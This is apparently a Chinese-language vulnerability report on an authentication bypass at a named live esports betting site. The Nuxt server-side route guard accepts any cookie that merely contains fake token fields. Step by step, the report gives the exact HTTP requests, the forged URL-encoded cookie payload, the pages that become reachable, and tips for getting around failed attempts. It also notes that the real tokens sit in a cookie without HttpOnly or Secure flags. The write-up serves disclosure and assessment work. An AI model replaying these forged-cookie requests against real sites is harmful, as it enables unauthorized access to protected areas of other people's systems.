# Nuxt SSR 路由守卫仅校验未签名 Cookie 字段存在性 → 伪造 ebisu-stream-2-earn 免登录进入 /console

## 前置条件
- 目标为 Nuxt（SSR）站点，登录态完全由客户端 cookie `ebisu-stream-2-earn`（vuex-persistedstate 明文 JSON）承载；
- 服务端路由守卫（Nuxt middleware）判据仅为 cookie JSON 内 `auth.kzApiUserToken` **与** `auth.accessToken` 同时存在（另有 `auth.email`&&`auth.code` 备选分支），不校验签名/有效期/真实会话；
- 无需任何账号或凭据，仅需能访问目标站点。

## 守卫原文（取自站点 bundle，原文未改动）
```js
var b=JSON.parse(L["ebisu-stream-2-earn"]),R=b.auth.kzApiUserToken&&b.auth.accessToken,J=b.auth.email&&b.auth.code;if(!R&&!J)return oe("/users/sign-in")
```
→ 只做字段存在性判断，伪造任意假值即可通过。

## 复现步骤（HTTPS/HTTP2，每请求间隔 ≥4.5s）
### 1) 基线：无 Cookie 时守卫踢回登录页
```
GET /console HTTP/2
Host: s2e.esportsbet.io
User-Agent: Mozilla/5.0 ... Chrome/131.0.0.0
```
→ HTTP/2 302，location: /users/sign-in，content-length: 0

### 2) 伪造 Cookie 进入已认证布局
```
GET /console HTTP/2
Host: s2e.esportsbet.io
Cookie: ebisu-stream-2-earn=%7B%22auth%22%3A%7B%22kzApiUserToken%22%3A%22FAKEKZ%22%2C%22accessToken%22%3A%22FAKEAT%22%2C%22refreshToken%22%3Anull%2C%22step%22%3A1%7D%2C%22app%22%3A%7B%22device%22%3A%22desktop%22%7D%7D
User-Agent: Mozilla/5.0 ... Chrome/131.0.0.0
```
→ HTTP/2 200，content-length: 285410，body 含 window.__NUXT__ 且 `layout:"default"`、`routePath:"/console"`、`auth:{kzApiUserToken:"FAKEKZ",accessToken:"FAKEAT"}`（伪造值被服务端原样回显，证明守卫只看存在性）

cookie JSON 明文（编码前）：
```json
{"auth":{"kzApiUserToken":"FAKEKZ","accessToken":"FAKEAT","refreshToken":null,"step":1},"app":{"device":"desktop"}}
```

### 3) 扩展面：其它已认证页面同样 302→200
- GET /console/earning → 200 / 288178B，__NUXT__ `routePath:"/console/earning"`，`earning:{earnings:[]}`（SSR 数据为空）
- GET /console/profile → 200 / 285077B
- GET /console/download_asset → 200 / 288437B

## 命中判据
- 同一路径无 Cookie 为 302 /users/sign-in，带伪造 Cookie 变 200；
- __NUXT__ 出现 `layout:"default"` 且 auth 对象原样回显伪造 token 值 = 守卫仅存在性校验成立。

## 佐证：cookie 由 js-cookie 非安全写入（bundle d44d4a7.js 原文）
```js
key:"ebisu-stream-2-earn", setItem: A.a.set(R,J,{expires:365,secure:!1})
```
→ 非 HttpOnly、无 Secure、365 天有效期：任意 XSS 或一次明文 HTTP 访问即可读取；其中 `accessToken`/`kzApiUserToken` 即调用后端 API 时使用的 Bearer / KZAPI-USER 凭据，泄露即等于凭据泄露。

## 影响边界（为何定级 low）
- s2e 站内无服务端数据拉取：nuxtServerInit 为 `try{}catch` 空实现，SSR data 为空（/console 页 __NUXT__ 中 `earning:{earnings:[]}`, `reports:{reports:[]}`, `user:{user:{...rates}}`）；
- 全部业务 API 基址为范围外 `https://w2e-api.esportsmatrix.io`，真实授权在 API 端校验，伪造假值 token 调 API 会被拒；
- 结论：本条只能拿到"已认证 UI 壳"（绕过前端路由守卫渲染已认证布局），拿不到用户/资金数据。

## 常见失败原因
- Cookie 值必须整体 URL 编码（JSON 的引号/冒号/逗号），漏编码会解析失败仍 302；
- `auth.kzApiUserToken` 或 `auth.accessToken` 缺任一字段 → 守卫不通过，仍 302；
- 前置 CDN/代理缓存 302 响应时，加随机 query 参数或换 /console/* 子路径再试；
- 命中但 __NUXT__ 中 layout 不是 "default" → 该路径可能不在守卫覆盖范围，换 /console/* 下的路径验证。